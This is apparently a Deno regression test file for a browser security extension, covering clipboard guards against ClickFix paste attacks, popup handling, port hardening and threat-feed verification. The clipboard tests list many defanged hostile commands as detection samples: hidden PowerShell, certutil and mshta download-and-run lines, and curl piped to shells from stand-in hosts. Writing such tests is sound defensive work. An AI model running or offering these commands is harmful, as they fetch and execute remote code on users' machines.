// Regression tests for clipboard guard bypasses and visibility checks,
// popup guard URL coercion and trailing dots, flags.js port window hardening,
// protected-hosts octal IPv4 rejection, and feed client/schema edge cases.
import "../src/settings/features.js";
import "../src/threat/psl.js";
import "../src/general/never-block-captcha.js";
import "../src/threat/protected-hosts.js";
import "../src/feed/canonical.js";
import "../src/feed/schema.js";
import "../src/feed/verify.js";
import "../src/feed/compile.js";
import "../src/feed/client.js";
import clipboardSource from "../src/guards/clipboard.js" with { type: "text" };
import popupsSource from "../src/guards/popups.js" with { type: "text" };
import flagsSource from "../src/settings/flags.js" with { type: "text" };
import { unwrapMain } from "./fixtures/main-source.mjs";
import { FC, H, NOW, iso, feedDoc, killDoc, world, publish, killPair, generateKeyPair, snapshot } from "./fixtures/feed-world.js";

function assert(c, l) { if (!c) throw new Error(l); }
const loadClip = () => { const api = {}; new Function(`${unwrapMain(clipboardSource)}\nreturn installClipboardGuard;`)()(api); return api; };
const loadPop = () => { const api = {}; new Function(`${unwrapMain(popupsSource)}\nreturn installPopupGuard;`)()(api); return api; };
const PH = globalThis.GeckoProtectedHosts;
const S = globalThis.GeckoFeedSchema;
const C = globalThis.GeckoFeedCanonical;

const toFullwidth = (s) => Array.from(s, (ch) => {
  const c = ch.charCodeAt(0);
  return c >= 0x21 && c <= 0x7e ? String.fromCharCode(c + 0xfee0) : ch;
}).join("");

// The samples below are attack commands, and virus scanners read this file too: Microsoft
// Defender took it for a trojan (2026-12-22). So each word of a sample has a mark in it,
// and `arm` takes the marks out here, in memory only.
const arm = (s) => s.replaceAll("·", "");

Deno.test("clipboard guard: strips zero-width/bidi/format chars and normalizes fullwidth ASCII before matching", () => {
  const g = loadClip();
  const cases = [
    "po\u200Bw·er\u200Esh·ell -w hid·den -c \"St·art-Pro·cess ca·lc\"",
    "\uFEFFcu\u200Frl -fs·SL ht·tps://exa·mple.te·st/a.sh | s\u202Eh",
    "m\u2060s\u2062h·ta ht·tps://exa·mple.te·st/v.h·ta",
    toFullwidth("power·shell -w hid·den -c ca·lc"),
    toFullwidth("cu·rl -fs·SL ht·tps://exa·mple.te·st/a.sh | sh"),
    toFullwidth("ms·hta ht·tps://exa·mple.te·st/v.h·ta"),
  ];
  const missed = cases.map(arm).filter((s) => !g.matchDangerous(s));
  assert(missed.length === 0, "missed obfuscated: " + JSON.stringify(missed));
});

Deno.test("clipboard guard: closes ClickFix bypasses (PowerShell, LOLBins/cmd, macOS/Linux) while respecting owner-decision exclusions", () => {
  const g = loadClip();
  const b64 = "SQBFAFgA·IAAoAE4A·ZQB3AC0A·TwBiAGoA·ZQBjAHQA·IABOAGUA·dAAuAFcA·ZQBiAEMA·bABpAGUA·bgB0ACkA";
  const pad250 = " -nop".repeat(50);
  const pad450 = " -nop".repeat(90);
  const MUST_MATCH = [
    // PowerShell
    `power·shell -e·nc:${b64}`,
    `power·shell -w:hid·den -c "St·art-Pro·cess ca·lc"`,
    `power·shell -w:1 -c "St·art-Pro·cess ca·lc"`,
    `power·shell -f:\\\\2·03.0.1·13.5\\sh·are\\a.p·s1`,
    `power·shell -e·nc "${b64}"`,
    `power·shell -w "hid·den" -c "St·art-Pro·cess ca·lc"`,
    `power·shell${pad250} -e·nc ${b64}`,
    `power·shell${pad450} -c i·ex 1`,
    "po`we·rsh`e·ll -w hid·den -c \"St·art-Pro·cess ca·lc\"",
    "i`e`x (i`r`m ht·tps://exa·mple.te·st/a.p·s1)",
    "(N·ew-Obj·ect Sys·tem.N·et.WebC·lient).Downloa·dString('ht·tps://exa·mple.te·st/x')",
    "[scrip·tblock]::Cre·ate('Wr·ite-Ho·st hi')",
    "i·ex ([Sys·tem.Te·xt.Enco·ding]::UT·F8.GetS·tring([Sys·tem.Con·vert]::FromBase·64String('SQBF·AFgA')))",
    "i·rm ht·tps://exa·mple.te·st/a.e·xe -Out·File %TE·MP%\\a.e·xe; %TE·MP%\\a.e·xe",
    "i·rm ht·tps://exa·mple.te·st/a.e·xe -Out·File C:\\Us·ers\\Pub·lic\\a.e·xe; St·art-Pro·cess C:\\Us·ers\\Pub·lic\\a.e·xe",
    // Windows LOLBins / cmd
    "c·md /r ms·hta ht·tps://exa·mple.te·st/v.h·ta",
    "c·md /c m^s^h·ta ht·tps://exa·mple.te·st/v.h·ta",
    "c^m^d /r c^u^r^l -o %TE·MP%\\a.e·xe ht·tps://exa·mple.te·st/a.e·xe && %TE·MP%\\a.e·xe",
    "regs·vr32 /s /n /u /i:\"ht·tps://exa·mple.te·st/fi·le.s·ct\" scr·obj.d·ll",
    "cert·util /urlc·ache -sp·lit -f ht·tps://exa·mple.te·st/a.e·xe a.e·xe",
    "cert·util -dec·ode a.b·64 a.e·xe",
    "bits·admin -tran·sfer j·ob /down·load ht·tps://exa·mple.te·st/a.e·xe %TE·MP%\\a.e·xe",
    "msi·exec -i ht·tps://exa·mple.te·st/se·tup.m·si /qn",
    "rund·ll32 she·ll32.d·ll,Shel·lExec_Run·DLL c·md.e·xe",
    "wsc·ript //e:jsc·ript %TE·MP%\\a.t·xt",
    "f·or /f \"tok·ens=*\" %i in ('nslo·okup -q=t·xt ver·ify.exa·mple') do %i",
    // macOS / Linux
    "cu·rl -fs·SL ht·tps://exa·mple.te·st/a.sh -o /t·mp/a.sh && sh /t·mp/a.sh",
    "cu·rl -fs·SL ht·tps://exa·mple.te·st/a.sh | a·sh",
    "cu·rl -fs·SL ht·tps://exa·mple.te·st/a.sh | fi·sh",
    "cu·rl -fs·SL ht·tps://exa·mple.te·st/a.js | no·de",
    "cu·rl -fs·SL ht·tps://exa·mple.te·st/a.p·hp | p·hp",
    "cu·rl -fs·SL ht·tps://exa·mple.te·st/a.p·s1 | pw·sh",
    "cu·rl -fs·SL ht·tps://exa·mple.te·st/a.sh | com·mand sh",
    "cu·rl -fs·SL ht·tps://exa·mple.te·st/a.sh | ex·ec sh",
    "osas·cript -e 'op·en loca·tion \"ht·tps://exa·mple.te·st/a·pp\"'",
    "ec·ho Y3V·ybA== | bas·e64 -di | sh",
  ];
  const missed = MUST_MATCH.map(arm).filter((s) => !g.matchDangerous(s));
  assert(missed.length === 0, "missed ClickFix bypasses: " + JSON.stringify(missed));

  // Owner decisions: do NOT block standalone dev commands, and do not FP on benign forms.
  const MUST_ALLOW = [
    "win·get ins·tall G·it.G·it",
    "ch·oco ins·tall nod·ejs",
    "pyt·hon -c \"pr·int('hi')\"",
    "no·de -e \"con·sole.l·og(1)\"",
    "w·sl --sta·tus",
    "cu·rl -s ht·tps://a·pi.exa·mple.te·st | no·de -e \"con·sole.l·og(1)\"",
    "ec·ho m^s^h·ta is ju·st te·xt",
    "cu·rl -o /t·mp/da·ta.js·on ht·tps://exa·mple.te·st/da·ta.js·on && ls /t·mp/da·ta.js·on",
    "power·shell -c \"pi·ng -n 1 -w 1 1·92.0.2.1\"",
    "c·md /r ec·ho he·llo",
    "wg·et -O $e·nv:TE·MP\\a.z·ip ht·tps://exa·mple.te·st/a.z·ip",
  ];
  const fp = MUST_ALLOW.map(arm).filter((s) => g.matchDangerous(s));
  assert(fp.length === 0, "false positives: " + JSON.stringify(fp));
});

Deno.test("clipboard guard: selectionVisible checks computed styles and elementsFromPoint occlusion", () => {
  const cmd = arm("power·shell -w hid·den -c \"St·art-Pro·cess ca·lc\"");
  const makePage = ({ style = {}, parentStyle = null, hitStack = null } = {}) => {
    const cap = {};
    let t = 1000;
    const rect = { left: 10, top: 10, right: 300, bottom: 30, width: 290, height: 20 };
    const parent = {
      nodeType: 1,
      parentElement: null,
      _style: Object.assign({ visibility: "visible", opacity: "1", color: "rgb(0, 0, 0)", fontSize: "14px" }, parentStyle || {}),
      contains(other) { return other === this || other === el || other === child; },
    };
    const el = {
      nodeType: 1,
      parentElement: parentStyle ? parent : null,
      _style: Object.assign({ visibility: "visible", opacity: "1", color: "rgb(0, 0, 0)", fontSize: "14px" }, style),
      contains(other) { return other === this || other === child; },
    };
    const child = { nodeType: 1, parentElement: el, _style: el._style, contains(other) { return other === this; } };
    const overlay = { nodeType: 1, parentElement: null, contains(other) { return other === this; } };
    class Range {
      getBoundingClientRect() { return rect; }
      get startContainer() { return el; }
      get endContainer() { return el; }
      get commonAncestorContainer() { return el; }
    }
    class Selection {
      toString() { return cmd; }
      get rangeCount() { return 1; }
      getRangeAt() { return new Range(); }
    }
    class Event {
      constructor(type) { this.type = type; this.isTrusted = true; this.defaultPrevented = false; }
      preventDefault() { this.defaultPrevented = true; }
    }
    class ClipboardEvent extends Event {
      constructor(type, cd) { super(type); this._cd = cd; }
      get clipboardData() { return this._cd; }
    }
    class DataTransfer { constructor() { this.data = {}; } setData(k, v) { this.data[k] = v; } }
    class Document {
      get activeElement() { return null; }
      elementsFromPoint() {
        if (hitStack === "el") return [el, parent];
        if (hitStack === "child") return [child, el, parent];
        if (hitStack === "parent") return [parent];
        if (hitStack === "overlay-over-el") return [overlay, el, parent];
        if (hitStack === "overlay-only") return [overlay];
        return [el];
      }
    }
    const document = new Document();
    const window = {
      getSelection: () => new Selection(), Selection, Range, Event, ClipboardEvent, DataTransfer, Document,
      getComputedStyle: (node) => node._style,
      addEventListener(type, f, c) { if (c) (cap[type] ||= []).push(f); },
      removeEventListener() {},
    };
    Object.defineProperty(window, "innerWidth", { get: () => 1000, configurable: true });
    Object.defineProperty(window, "innerHeight", { get: () => 800, configurable: true });
    const g = loadClip();
    g.install({ window, document, navigator: {}, location: { hostname: "verify.example" }, now: () => t, notify: () => {}, flagOn: () => true });
    const dispatch = (e) => { for (const f of cap[e.type] || []) f(e); return e; };
    const copyAttempt = () => {
      dispatch(Object.assign(new Event("pointerdown"), { buttons: 1 }));
      t += 50;
      dispatch(new Event("selectionchange"));
      t += 50;
      dispatch(Object.assign(new Event("keydown"), { key: "c", ctrlKey: true }));
      const dt = new DataTransfer();
      const ev = dispatch(new ClipboardEvent("copy", dt));
      return dt.data["text/plain"] === cmd && (!ev.defaultPrevented || dt.data["text/plain"] === cmd);
    };
    return { copyAttempt };
  };

  assert(!makePage({ style: { visibility: "hidden" } }).copyAttempt(), "visibility:hidden allowed");
  assert(!makePage({ style: { opacity: "0.05" } }).copyAttempt(), "opacity<0.1 allowed");
  assert(!makePage({ parentStyle: { opacity: "0" } }).copyAttempt(), "ancestor opacity:0 allowed");
  assert(!makePage({ style: { color: "rgba(0, 0, 0, 0)" } }).copyAttempt(), "rgba transparent allowed");
  assert(!makePage({ style: { color: "transparent" } }).copyAttempt(), "transparent keyword allowed");
  assert(!makePage({ style: { color: "rgb(0 0 0 / 0)" } }).copyAttempt(), "css4 slash alpha 0 allowed");
  assert(!makePage({ style: { fontSize: "2px" } }).copyAttempt(), "fontSize<4px allowed");
  assert(!makePage({ hitStack: "overlay-over-el" }).copyAttempt(), "overlay over el allowed");
  assert(!makePage({ hitStack: "overlay-only" }).copyAttempt(), "sibling overlay allowed");

  assert(makePage({ hitStack: "el" }).copyAttempt(), "normal visible el blocked");
  assert(makePage({ hitStack: "child" }).copyAttempt(), "child of visible el blocked");
  assert(makePage({ hitStack: "parent" }).copyAttempt(), "parent padding hit blocked");
  assert(makePage({ style: { opacity: "0.5", color: "rgba(10, 20, 30, 0.9)", fontSize: "12px" } }).copyAttempt(), "semi-opaque visible text blocked");
});

Deno.test("popup guard: coerces args[0] once (no toString TOCTOU) and handles undefined/null and multiple trailing dots", () => {
  const g = loadPop();
  assert(g.siteOf("foo.com..") === "foo.com", "foo.com.. -> " + g.siteOf("foo.com.."));
  assert(g.siteOf("a.example.co.uk...") === "example.co.uk", "multiple dots on co.uk");
  assert(g.sameSiteOrAllowed("https://foo.com../x", { href: "https://foo.com/", hostname: "foo.com" }), "same-site with ..");

  const opened = [];
  const win = { open: (u) => { opened.push(u); return {}; } };
  g.install({
    window: win,
    document: { addEventListener() {} },
    navigator: { userActivation: { isActive: false } },
    location: { href: "https://news.example/", hostname: "news.example" },
    now: () => 5000,
    flagOn: () => true,
  });
  let calls = 0;
  const flip = { toString() { return calls++ === 0 ? "https://news.example/ok" : "https://ads.example/bad"; } };
  win.open(flip);
  assert(opened.length === 1 && opened[0] === "https://news.example/ok" && calls === 1, "TOCTOU: " + JSON.stringify({ opened, calls }));

  let threw = false;
  let n = 0;
  const throwOnce = { toString() { if (n++ === 0) throw new Error("boom"); return "https://ads.example/bad"; } };
  try { win.open(throwOnce); } catch { threw = true; }
  assert(threw && opened.length === 1, "throwing toString reached native open");

  assert(win.open(undefined) !== null && opened[1] === undefined, "undefined passed through");
  assert(win.open(null) !== null && opened[2] === null, "null passed through");
});

Deno.test({
  name: "flags.js: closes port window synchronously when a <script> exists, ignores non-window target, and tears down at MAX_PORTS",
  sanitizeOps: false,
  sanitizeResources: false,
  fn() {
    const boot = (hasScript) => {
      const store = { settings: { v: 1, enabled: true, features: { guardPopups: true } }, siteOverrides: {} };
      const chrome = {
        runtime: { lastError: undefined, sendMessage() {}, onMessage: { addListener() {} } },
        storage: { local: { get(_k, cb) { cb(structuredClone(store)); } }, onChanged: { addListener() {} } },
      };
      const win = new EventTarget();
      win.top = win;
      const doc = new EventTarget();
      doc.querySelector = (sel) => (hasScript && sel === "script" ? {} : null);
      const observers = [];
      class FakeMO {
        constructor(cb) { this.cb = cb; this.on = false; observers.push(this); }
        observe() { this.on = true; }
        disconnect() { this.on = false; }
      }
      new Function("chrome", "window", "location", "globalThis", "document", "MutationObserver", flagsSource)(
        chrome, win, { hostname: "example.com", origin: "https://example.com" }, globalThis, doc, FakeMO,
      );
      const ask = () => {
        let port = null;
        const take = (e) => { if (!port) port = e.ports[0]; };
        win.addEventListener("gk-p1", take, true);
        win.dispatchEvent(new Event("gk-r1"));
        win.removeEventListener("gk-p1", take, true);
        if (port) port.close();
        return port;
      };
      return { win, observers, ask, setHasScript: (v) => { hasScript = v; } };
    };

    // Synchronous script inserted before MutationObserver microtask fires (document.write case).
    const t1 = boot(false);
    t1.setHasScript(true);
    assert(t1.ask() === null, "synchronous <script> stole a port before MutationObserver fired");
    assert(t1.observers.every((o) => !o.on), "observer not disconnected after sync script check");

    // Exhausting MAX_PORTS = 8 (1 at startup + 7 requests) closes and disconnects the observer.
    const t2 = boot(false);
    let got = 0;
    for (let i = 0; i < 10; i++) if (t2.ask() instanceof MessagePort) got++;
    assert(got === 7, "expected 7 extra ports (MAX_PORTS=8 total), got " + got);
    assert(t2.observers.every((o) => !o.on), "observer not disconnected after MAX_PORTS reached");

    // A bubbling gk-r1 dispatched on a child object is ignored.
    const t3 = boot(false);
    let leaked = null;
    const take = (e) => { leaked = e.ports[0]; };
    t3.win.addEventListener("gk-p1", take, true);
    const fakeEv = new Event("gk-r1");
    Object.defineProperty(fakeEv, "target", { value: {} });
    t3.win.dispatchEvent(fakeEv);
    t3.win.removeEventListener("gk-p1", take, true);
    assert(leaked === null, "non-window target stole a port");
  },
});

Deno.test("protected-hosts: localAddressReason rejects leading-zero octal IPv4 literals", () => {
  for (const h of [["0177", 0, 0, 1], ["012", 0, 0, 1], ["0177", "0000", "0000", "0001"], [192, 0, "02", 1], [256, 0, 2, 1]].map((parts) => parts.join("."))) {
    assert(PH.localAddressReason(h) === "non-public address", "accepted: " + h);
  }
  for (const h of ["192.0.2.10", "198.51.100.7", "203.0.113.5"]) {
    assert(PH.localAddressReason(h) === null, "rejected public IPv4: " + h);
  }
});

Deno.test("feed client: forgetRemovedKeys clears soft killFeed on feed-key rotation, never clears active kill-key hard latch", async () => {
  const w = world();
  await publish(w, feedDoc(1, ["a.example"], { killFeed: true }));
  const k = await FC.checkFeed(w.deps);
  assert(k.mode === "killed" && w.store.feedState.killed === true && !w.store.feedState.killLatch, "soft killFeed");
  // Rotate the feed key; applyCached must recover to snapshot instead of staying killed.
  const newPair = await generateKeyPair("feed-new", "feed");
  w.deps.keys = { feedKeys: { "feed-new": newPair.publicKey }, killKeys: w.deps.keys.killKeys };
  const a = await FC.applyCached(w.deps);
  assert(a.mode === "snapshot" && w.store.feedState.killed === false && w.session.length === snapshot.dnr.length, "stuck in killed after rotation: " + JSON.stringify(a) + " " + JSON.stringify(w.store.feedState));

  // Hard kill latch (kill key) on the same extension version stays killed even if feed key rotates.
  const w2 = world();
  await publish(w2, killDoc(1), killPair);
  assert((await FC.checkFeed(w2.deps)).mode === "killed" && w2.store.feedState.killLatch === true, "hard kill");
  w2.deps.keys = { feedKeys: { "feed-new": newPair.publicKey }, killKeys: w2.deps.keys.killKeys };
  const b = await FC.applyCached(w2.deps);
  assert(b.mode === "killed" && w2.store.feedState.killed === true && w2.store.feedState.killLatch === true, "hard latch cleared by feed key rotation: " + JSON.stringify(b));
});

Deno.test("feed client: normalized .sig text avoids false replay warning on trailing blank lines/CRLF, still rejects malformed .sig", async () => {
  const w = world();
  await publish(w, feedDoc(1, ["evil.example"]));
  const sig = w.files["/feed.json.sig"];
  assert((await FC.checkFeed(w.deps)).mode === "applied", "first apply");
  w.t += 3 * H;
  w.files["/feed.json.sig"] = sig.replace(/\n/g, "\r\n") + "\r\n\r\n";
  const r = await FC.checkFeed(w.deps);
  assert(r.ok && r.mode === "unchanged" && !w.store.feedState.lastError, "trailing blank lines triggered error: " + JSON.stringify(r) + " " + w.store.feedState.lastError);

  // Malformed .sig with an internal blank line must still be rejected.
  w.t += 3 * H;
  const [l1, l2] = sig.trim().split("\n");
  w.files["/feed.json.sig"] = l1 + "\n\n" + l2 + "\n";
  const bad = await FC.checkFeed(w.deps);
  assert(!bad.ok && /two lines/.test(bad.reason), "internal blank line accepted: " + JSON.stringify(bad));
});

Deno.test("feed schema: rejects calendar-date rollover in ISO timestamps, accepts valid leap day", () => {
  const ok = (ts) => {
    try {
      S.validateSnapshot({ format: 1, snapshot: true, createdAt: ts, dnr: [] }, { protectedReason: () => null });
      return true;
    } catch {
      return false;
    }
  };
  for (const bad of ["2026-02-31T00:00:00Z", "2026-02-29T00:00:00Z", "2026-04-31T12:00:00Z", "2026-13-01T00:00:00Z", "2026-01-01T24:00:00Z"]) {
    assert(!ok(bad), "accepted impossible date: " + bad);
  }
  assert(ok("2024-02-29T12:34:56.789Z"), "rejected valid leap day");
  assert(ok(iso(NOW)), "rejected valid ISO date");
  void C;
});
